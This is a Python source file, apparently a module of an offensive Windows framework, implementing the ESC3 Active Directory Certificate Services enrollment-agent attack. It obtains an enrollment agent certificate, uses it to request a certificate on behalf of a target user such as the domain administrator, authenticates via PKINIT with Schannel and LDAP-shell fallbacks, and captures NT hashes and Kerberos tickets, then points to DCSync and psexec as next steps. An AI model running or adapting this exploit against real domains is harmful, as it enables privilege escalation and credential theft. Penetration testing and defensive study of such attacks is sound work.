"""
winxploit.modules.ad.adcs.esc3 - ESC3: Enrollment Agent Abuse
===============================================================

Exploits **ESC3** -- a two-stage attack using the Certificate Request
Agent EKU (OID 1.3.6.1.4.1.311.20.2.1) to request certificates on
behalf of other users.

**Vulnerability conditions**:

1. Template A has the *Certificate Request Agent* EKU, the attacker can
   enroll, and manager approval is not required.
2. Template B allows enrollment agents (co-sign), has a client-auth EKU,
   and does not restrict enrollment agents.

**Attack flow** (two steps):

1. **Step 1**: Request an enrollment agent certificate using Template A.
   This certificate gives the attacker the right to request certificates
   on behalf of other users.
2. **Step 2**: Use the enrollment agent certificate to request a
   certificate for the target user using Template B (the ``-on-behalf-of``
   parameter).
3. Authenticate with the resulting certificate to obtain TGT/NT hash.

**OPSEC Considerations**:

- Two certificate enrollment events are generated.
- The second enrollment event records the on-behalf-of identity.
- OPSEC rating: MEDIUM.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg


class ESC3Module(BaseModule):
    """Exploit ESC3: use an enrollment agent certificate to request
    certificates on behalf of arbitrary users (two-stage attack).

    Typical usage::

        use ad/adcs/esc3
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set AGENT_TEMPLATE EnrollmentAgentTemplate
        set TARGET_TEMPLATE User
        set TARGET_USER administrator@corp.local
        run
    """

    name = "ad/adcs/esc3"
    description = (
        "ESC3 -- enrollment agent certificate abuse to request "
        "certificates on behalf of other domain users"
    )
    authors = [
        "Will Schroeder (Certified Pre-Owned)",
        "Lee Christensen (Certified Pre-Owned)",
        "Oliver Lyak (Certipy)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/certified-pre-owned-d95910965cd2",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Two certificate enrollment events (Event ID 4887) on the CA",
        "On-behalf-of enrollment recorded in CA database",
        "PKINIT Kerberos authentication events (4768, 4769)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="AGENT_TEMPLATE",
            description="Template with Certificate Request Agent EKU (step 1)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_TEMPLATE",
            description="Template allowing co-sign / on-behalf-of enrollment (step 2)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Target user to request a certificate on behalf of (DOMAIN\\user)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme for Certipy",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    async def check(self, session: Any) -> CheckResult:
        """Check for ESC3-vulnerable template pair."""
        wrapper = self._build_wrapper()

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            agent_template = self.get_option("AGENT_TEMPLATE")
            found_agent = False
            for tpl in find_result.templates:
                if tpl.template_name.lower() == agent_template.lower() and (tpl.enrollment_agent or any(
                    "ESC3" in v.upper() for v in tpl.vulnerabilities
                )):
                    found_agent = True
                    break

            if found_agent:
                return CheckResult.likely_vulnerable(
                    confidence=0.90,
                    details=(
                        f"Enrollment agent template '{agent_template}' found; "
                        f"ESC3 two-stage attack is likely feasible"
                    ),
                )

            return CheckResult.not_vulnerable(
                details=(
                    f"Template '{agent_template}' does not appear to be an "
                    f"enrollment agent template"
                ),
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the two-stage ESC3 attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        agent_template = self.get_option("AGENT_TEMPLATE")
        target_template = self.get_option("TARGET_TEMPLATE")
        target_user = self.get_option("TARGET_USER")
        domain = self.get_option("DOMAIN")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append("  ESC3 -- Enrollment Agent Abuse (Two-Stage)")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:        {self.get_option('RHOST')}")
        output_lines.append(f"  Domain:           {domain}")
        output_lines.append(f"  CA:               {ca_name}")
        output_lines.append(f"  Agent template:   {agent_template}")
        output_lines.append(f"  Target template:  {target_template}")
        output_lines.append(f"  Target user:      {target_user}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # ------------------------------------------------------------------
            # Stage 1: Obtain enrollment agent certificate
            # ------------------------------------------------------------------
            output_lines.append(
                "[*] Stage 1: Requesting enrollment agent certificate ..."
            )
            output_lines.append(f"[*]   Template: {agent_template}")

            agent_req = await wrapper.req(
                session,
                ca=ca_name,
                template=agent_template,
                scheme=scheme,
            )

            if not agent_req.success or not agent_req.pfx_path:
                return ModuleResult.failure(
                    error=(
                        f"Failed to obtain enrollment agent certificate from "
                        f"'{agent_template}': {'; '.join(agent_req.errors) or 'Unknown'}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Enrollment agent certificate obtained!")
            output_lines.append(f"[+]   PFX file: {agent_req.pfx_path}")
            artifacts.append(Artifact(
                artifact_type=ArtifactType.FILE,
                path=agent_req.pfx_path,
                action=ArtifactAction.CREATED,
                description="ESC3 enrollment agent certificate",
            ))
            output_lines.append("")

            # ------------------------------------------------------------------
            # Stage 2: Request certificate on behalf of target user
            # ------------------------------------------------------------------
            output_lines.append(
                "[*] Stage 2: Requesting certificate on behalf of target user ..."
            )
            output_lines.append(f"[*]   Template: {target_template}")
            output_lines.append(f"[*]   On behalf of: {target_user}")

            target_req = await wrapper.req(
                session,
                ca=ca_name,
                template=target_template,
                on_behalf_of=target_user,
                pfx=agent_req.pfx_path,
                scheme=scheme,
            )

            if not target_req.success or not target_req.pfx_path:
                return ModuleResult.failure(
                    error=(
                        f"Failed to request certificate on behalf of '{target_user}': "
                        f"{'; '.join(target_req.errors) or 'Unknown'}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Certificate for target user obtained!")
            output_lines.append(f"[+]   PFX file: {target_req.pfx_path}")
            artifacts.append(Artifact(
                artifact_type=ArtifactType.FILE,
                path=target_req.pfx_path,
                action=ArtifactAction.CREATED,
                description=f"ESC3 certificate for {target_user}",
            ))
            output_lines.append("")

            # ------------------------------------------------------------------
            # Stage 3: Validate certificate before authentication
            # ------------------------------------------------------------------
            output_lines.append("[*] Stage 3: Validating target certificate ...")

            pfx_check = CertipyWrapper.validate_pfx(target_req.pfx_path)
            if pfx_check.errors:
                for err in pfx_check.errors:
                    output_lines.append(f"[!] PFX validation: {err}")
            if pfx_check.key_size:
                output_lines.append(
                    f"[*]   Key: {pfx_check.key_type} {pfx_check.key_size} bits"
                )
            if pfx_check.expired:
                output_lines.append("[!] WARNING: Certificate is expired")
            if pfx_check.weak_key:
                output_lines.append(
                    f"[!] WARNING: Key size {pfx_check.key_size} bits is below 2048"
                )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Stage 4: PKINIT authentication
            # ------------------------------------------------------------------
            output_lines.append("[*] Stage 4: Authenticating via PKINIT ...")

            auth_result = await wrapper.auth(
                session,
                pfx=target_req.pfx_path,
                domain=domain,
                dc_ip=self.get_option("RHOST"),
            )

            if auth_result.success and auth_result.nt_hash:
                output_lines.append("[+] PKINIT authentication successful!")
                output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                credentials.append(CredentialInfo(
                    cred_type="ntlm_hash",
                    domain=domain,
                    username=auth_result.username or target_user,
                    value=auth_result.nt_hash,
                    source=f"ESC3 enrollment agent via '{agent_template}'",
                ))
                if auth_result.ccache_path:
                    output_lines.append(f"[+]   ccache: {auth_result.ccache_path}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description=f"Kerberos TGT ccache for {target_user}",
                    ))
            else:
                output_lines.append(
                    "[-] PKINIT authentication failed -- attempting fallback ..."
                )
                # Try Schannel / LDAP shell fallback
                fallback_result = await wrapper._try_schannel_auth(
                    session, target_req.pfx_path, auth_result
                )
                if not fallback_result.success:
                    fallback_result = await wrapper._try_ldap_shell_auth(
                        session, target_req.pfx_path, fallback_result
                    )
                if fallback_result.success:
                    output_lines.append("[+] Fallback authentication succeeded!")
                    auth_result = fallback_result
                    if auth_result.nt_hash:
                        output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                        credentials.append(CredentialInfo(
                            cred_type="ntlm_hash",
                            domain=domain,
                            username=auth_result.username or target_user,
                            value=auth_result.nt_hash,
                            source=f"ESC3 Schannel/LDAP fallback via '{agent_template}'",
                        ))
                else:
                    output_lines.append("[-] All authentication methods failed")

            # Summary
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC3 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append("  Agent cert obtained:  Yes")
            output_lines.append("  Target cert obtained: Yes")
            output_lines.append(
                f"  PKINIT auth:          {'Success' if auth_result.success else 'Failed'}"
            )
            if auth_result.nt_hash:
                output_lines.append(f"  NT hash:              {auth_result.nt_hash}")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC3 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC3",
                "ca_name": ca_name,
                "agent_template": agent_template,
                "target_template": target_template,
                "target_user": target_user,
                "agent_pfx": agent_req.pfx_path,
                "target_pfx": target_req.pfx_path,
                "pkinit_success": auth_result.success,
                "nt_hash": auth_result.nt_hash,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=["credential/kerberos/dcsync", "lateral/psexec"],
            start_time=start_time,
            end_time=end_time,
        )

    def _build_wrapper(self) -> CertipyWrapper:
        """Construct a CertipyWrapper with input validation."""
        target = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")

        sanitize_command_arg(target)
        sanitize_command_arg(domain)
        sanitize_command_arg(username)
        if password:
            sanitize_command_arg(password)
        if ntlm_hash:
            sanitize_command_arg(ntlm_hash)

        return CertipyWrapper(
            target=target,
            domain=domain,
            username=username,
            password=password,
            ntlm_hash=ntlm_hash,
        )
